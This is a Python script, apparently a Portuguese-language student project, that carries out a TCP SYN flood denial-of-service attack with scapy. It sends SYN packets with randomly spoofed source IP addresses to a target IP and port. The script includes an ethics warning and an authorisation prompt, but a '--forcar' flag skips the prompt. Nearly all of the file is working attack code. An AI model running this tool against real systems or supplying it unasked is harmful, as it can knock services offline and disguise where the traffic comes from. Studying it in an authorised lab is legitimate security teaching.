#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SYN Flood (TCP) - Projeto LPD
------------------------------
Envia muitos pacotes TCP com a flag SYN para uma porta do alvo, usando
endereços de origem falsos (IP spoofing). O objetivo é esgotar a tabela
de ligações semi-abertas do servidor (ataque SYN flood / DoS).

AVISO ÉTICO/LEGAL:
  Só usar contra máquinas próprias ou com autorização, em laboratório.
  Requer privilégios de root (criação de pacotes em bruto).

Técnica:
  Normalmente o TCP faz um handshake de 3 vias: SYN -> SYN/ACK -> ACK.
  Aqui enviamos só o SYN, muitas vezes e com IP de origem aleatório, por
  isso o servidor fica à espera do ACK que nunca chega (ligação semi-aberta).
  Usamos a biblioteca scapy para construir os pacotes manualmente.

Uso (como root):
  sudo python3 synflood.py <ip> <porta> [-n 500]
  sudo python3 synflood.py 127.0.0.1 80 -n 200"""

import argparse
import random     # gerar IPs e portas de origem aleatorios
import sys

# scapy permite construir e enviar pacotes de rede a baixo nivel.
try:
    from scapy.all import IP, TCP, send
except ImportError:
    print("[!] scapy nao esta instalado. Instale com: pip install scapy")
    sys.exit(1)


def ip_aleatorio():
    """Gera um endereço IPv4 de origem aleatório (spoofing)."""
    return ".".join(str(random.randint(1, 254)) for _ in range(4))


def syn_flood(alvo, porta, n_pacotes):
    """
    Envia n_pacotes SYN para alvo:porta, cada um com IP de origem falso.
    """
    print(f"[*] A enviar {n_pacotes} pacotes SYN para {alvo}:{porta} ...")
    for i in range(n_pacotes):
        # camada IP: origem falsa, destino = alvo
        camada_ip = IP(src=ip_aleatorio(), dst=alvo)
        # camada TCP: porta de origem aleatoria, flag S (SYN)
        camada_tcp = TCP(sport=random.randint(1024, 65535),
                         dport=porta, flags="S")
        # verbose=0 evita que o scapy imprima cada envio
        send(camada_ip / camada_tcp, verbose=0)
        if (i + 1) % 50 == 0:
            print(f"    ... {i + 1} pacotes enviados", end="\r")
    print(f"\n[*] Concluido: {n_pacotes} pacotes SYN enviados.")


def main():
    parser = argparse.ArgumentParser(description="SYN Flood para testes DoS controlados (Projeto LPD).")
    parser.add_argument("alvo", help="IP alvo (proprio ou autorizado)")
    parser.add_argument("porta", type=int, help="porta TCP alvo (ex: 80)")
    parser.add_argument("-n", "--numero", type=int, default=500,
                        help="numero de pacotes SYN (default: 500)")
    parser.add_argument("--forcar", action="store_true",
                        help="nao pedir confirmacao")
    args = parser.parse_args()

    print(f"[!] SYN flood contra {args.alvo}:{args.porta} ({args.numero} pacotes)")
    if not args.forcar:
        resposta = input("    Confirma que tem autorizacao para este alvo? (s/N) ")
        if resposta.strip().lower() != "s":
            print("[-] Cancelado.")
            sys.exit(0)

    try:
        syn_flood(args.alvo, args.porta, args.numero)
    except PermissionError:
        print("[!] Precisa de privilegios de root: use 'sudo'.")


if __name__ == "__main__":
    main()
